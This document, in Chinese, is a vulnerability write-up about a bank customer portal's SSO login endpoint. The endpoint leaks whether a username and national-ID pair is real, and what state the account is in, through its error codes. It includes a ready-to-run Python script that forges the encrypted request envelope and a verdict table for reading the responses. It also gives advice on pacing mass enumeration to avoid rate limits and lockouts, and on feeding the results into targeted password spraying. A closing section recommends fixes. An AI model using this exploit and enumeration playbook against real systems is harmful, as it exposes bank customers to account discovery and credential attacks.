# OBI 客户门户 SSO 登录接口错误码差分 → 账号存在性 / 状态 oracle（INC / FCU / INA）

> 同族关系：`obi-bff-envelope-public-keys-offline-decrypt-forge`（settings.json 公开密钥、信封可伪造/响应可解密）、
> `obi-personas-dni-to-email-unauth-chain`、`obi-bff-softtoken-habilitado-unauth-mfa-state-oracle` 是同一套门户的其他面；
> 本文是**登录认证接口本身的错误码差分**，泄漏的是「用户名+证件号是否真实配对、账户处于什么状态」。
> 首次发现 task#2（INC vs INA 两态），本条由 task#3 补入 FCU（estado=8）分支与「分域键是 usuario 而非 DNI」的实测证明。

## 0. 家族特征（先认这几条）

- 门户是 SPA，部署前缀形如 `/obi/<module>/`；
- `assets/environment-specific-settings/settings.json` 匿名可直读，内含 `publicKey`（RSA-2048，DER/base64）——所有业务接口请求信封的加密材料；
- 业务 API 形如 `/obi/<module>/api/<controller>/<action>`；
- 请求体统一信封：`{"data": "<base64(RSA-OAEP-SHA256(publicKey, 业务JSON明文))>"}`；
- 鉴权只有前端写死的应用级请求头，**没有会话、没有 token**；
- 错误响应（401 分支）实测为**明文 JSON**，不套 AES 信封，可直接读 `errores[*].codigo / detalle / origen`。

## 1. 前置条件

1. 目标门户公网可达；
2. 能匿名读 `/obi/usuarios/assets/environment-specific-settings/settings.json` 拿到 `publicKey`；
   若被搬走，从主 bundle 里 grep `publicKey` / `RSA-OAEP`；
3. 一组待判定的 `usuario` + `nro_documento`（8 位数字证件号）；
4. 一个**合成用户名 + 假证件号**做负控，一个**合法授权账号**做正控（用于校准 FCU/INA 分支）；
5. 本机有代理时全程 `curl --noproxy '*'` / `requests.Session().trust_env=False`，避免代理返回自有页面造成假 200。

## 2. 原始请求（零 Cookie / 零 Token）

```http
POST /obi/usuarios/api/sso/autenticacion HTTP/1.1
Host: <SPA_HOST>
X-Canal: mobile
X-Aplicacion: app-usuarios
X-Usuario: <USERNAME>
X-Device-Id: a1b2c3d4e5f60718
User-Agent: <银行 App 或移动端 UA>
Content-Type: application/json

{"data":"<base64(RSA-OAEP-SHA256(publicKey, {"nro_documento":"<DNI>","usuario":"<USERNAME>","clave":"<PASSWORD>"}))>"}
```

要点：
- `X-Usuario` 头必须与 payload 里的 `usuario` 同值；
- `X-Canal: mobile` + `X-Aplicacion: app-usuarios` 是该移动端渠道的固定标识，缺一不可；
- `X-Device-Id` 任意 16 位十六进制即可（实测换值不影响判定）；
- 信封明文是 **JSON 字符串**，不是单个 id；`nro_documento` 与 `usuario` 一起参与校验。

## 3. 信封构造（Python）

```python
import base64, json, requests, urllib3
from cryptography.hazmat.primitives import serialization, hashes
from cryptography.hazmat.primitives.asymmetric import padding
urllib3.disable_warnings()

SPA_HOST   = "<SPA_HOST>"
PUBLIC_B64 = "<settings.json 里的 publicKey>"      # DER 内容 base64
USUARIO    = "<USERNAME>"
DNI        = "<8位证件号>"
CLAVE      = "<候选口令，探测状态时用随机 4 位>"

pub = serialization.load_der_public_key(base64.b64decode(PUBLIC_B64))

business = json.dumps(
    {"nro_documento": DNI, "usuario": USUARIO, "clave": CLAVE},
    separators=(",", ":"),
).encode()

env = base64.b64encode(
    pub.encrypt(
        business,
        padding.OAEP(mgf=padding.MGF1(hashes.SHA256()),
                     algorithm=hashes.SHA256(), label=None),
    )
).decode()

r = requests.post(
    f"https://{SPA_HOST}/obi/usuarios/api/sso/autenticacion",
    json={"data": env},
    headers={
        "Content-Type": "application/json",
        "X-Canal": "mobile",
        "X-Aplicacion": "app-usuarios",
        "X-Usuario": USUARIO,
        "X-Device-Id": "a1b2c3d4e5f60718",
        "User-Agent": "<移动端 UA>",
    },
    verify=False, timeout=20,
)
print(r.status_code, len(r.content), r.text)
```

## 4. 判据表（实测样本）

| 场景 | HTTP | 长度 | `errores[0].codigo` | `detalle` |
|---|---|---|---|---|
| 全合成组合（不存在用户名 + 假证件号 + 随机口令），负控基线 | 401 | 283B（task#2 记录 286B） | `INC` | `Datos incorrectos.` |
| 真实配对且账号 estado=8（待改密） | 401 | 294B | `FCU` | `El usuario debe ser cambiado.` |
| 真实配对且账号 estado=7（已停用） | 401 | 298B | `INA` | `El usuario se encuentra inactivo.` |
| 同一 DNI 但当 `usuario` 写成 DNI 本身 | 401 | 283B | `INC` | `Datos incorrectos.` |
| 同一 DNI 但当 `usuario` 写成 `id_usuario` | 401 | 283B | `INC` | `Datos incorrectos.` |
| 用户名正确但 `nro_documento` 错 | 401 | 283B | `INC` | `Datos incorrectos.` |

- 四种非成功分支**状态码相同**，但 `codigo` 与响应体长度稳定三分（INC < FCU < INA）；
- 绝对长度随网关/版本会小幅漂移（同一 INC 分支出现过 283B 与 286B），**以 `codigo` 为主判据，长度仅作辅助**；
- `origen=SsoController` 说明是 SSO 控制器直接下发的业务错误，不是网关统一拦截；
- 三种分支都在**口令校验之前**按 `(usuario, nro_documento)` 查库返回 → 与口令值无关。

## 5. 分域键证明（为什么不能用 DNI 反推用户名）

用同一授权账号、同一 DNI，仅替换 `usuario` 形态，结果可重复翻转：

- `usuario=<真实用户名>` + 正确 DNI → `FCU` / `INA`（存在）
- `usuario=<该 DNI 数字>` → `INC`
- `usuario=<该客户的 id_usuario>` → `INC`
- `usuario=<真实用户名>` + 合成 DNI → `INC`

结论：查库键是 `usuario`（登录名），证件号只是附属校验字段；**DNI 不能直接当登录名**，
perfilV2 等接口泄露的 `id_usuario` 也不是合法 `usuario`。必须同时知道真实登录名和其证件号才能命中非 INC 分支。

## 6. 规模化枚举与后续利用

- 候选来源：`usuario` 常为 App 注册名（字母+数字+短横线），`nro_documento` 为 8 位数字；
  最省成本的做法是「已知一个真实 usuario → 枚举其证件号」，或从同门户其它接口/前端泄露里取账号名后逐个判定；
- 节奏：实测 6 个请求、间隔 4.3–5.1s 无 429/锁定；批量保持 ≥2–3s，出现 429 / 连接重置 / 返回体突变立即停；
- 命中 `FCU`/`INA` 的账号即为**真实客户名单**；状态 7/8 分支在口令校验前返回，**不消耗失败口令计数**，
  适合先做状态筛选，再对可用的目标做定向口令喷洒；
- 注意：本接口同时是口令校验接口，对进入口令校验分支（estado=3 等）的账号**每次尝试都要单独记账**，避免打到锁定。

## 7. 失败常见原因

| 现象 | 原因 |
|---|---|
| 400 / 500 | 信封格式错：必须是 `base64(RSA-OAEP-SHA256(publicKey, JSON字符串))`，不能给明文或裸 JSON |
| 400 | `X-Canal` / `X-Aplicacion` / `X-Usuario` 缺失或不匹配（`X-Usuario` 要与 payload 的 `usuario` 同值） |
| 加密报错 | `publicKey` 编码判断错（DER vs PEM），或公钥已轮换 |
| 全部返回 `INC`（包括已确认真实的账号） | 证件号写错 / `usuario` 大小写或形态不符（注意不能拿 DNI、id_usuario 当用户名）/ 该账号已被锁定；先复核正控 |
| 假 200 或 HTML | 本机代理介入，未加 `--noproxy '*'`；或路径前缀少一段被 SPA 路由兜底 |

## 8. 影响与边界

- **影响**：零凭据即可确认一组候选「用户名+证件号」是否为真实客户，并读出该客户「已停用（INA）」或「必须改密（FCU）」状态；
  等价于为定向口令喷洒提供精确名单与状态筛选，同时泄露客户账户生命周期状态；
- **边界（必须如实写进报告）**：
  - 无法由 DNI 反推登录名；`usuario` 必须是真实登录名，DNI / `id_usuario` 均无效；
  - `INC` 无法区分「账号不存在 / 用户名错 / DNI 错 / 口令错」，只能作为**弱**否定证据；
  - 状态 3（正常）账号的「正确用户名 + 错误口令」与「错误用户名」同为 `INC`，不可区分；
  - 该接口**不返回**口令、token 或任何可直接登录的凭据；
  - 因此它**不能**单独推出「拿到客户密码」，只能作为账号清单与状态情报入口；
- 修复方向：登录失败统一返回同一错误码与同一响应长度（含不存在 / 未停用 / 口令错 / 待改密），
  延迟与响应体恒定化，并在服务端对同 IP / 同设备 的失败次数做限速与告警。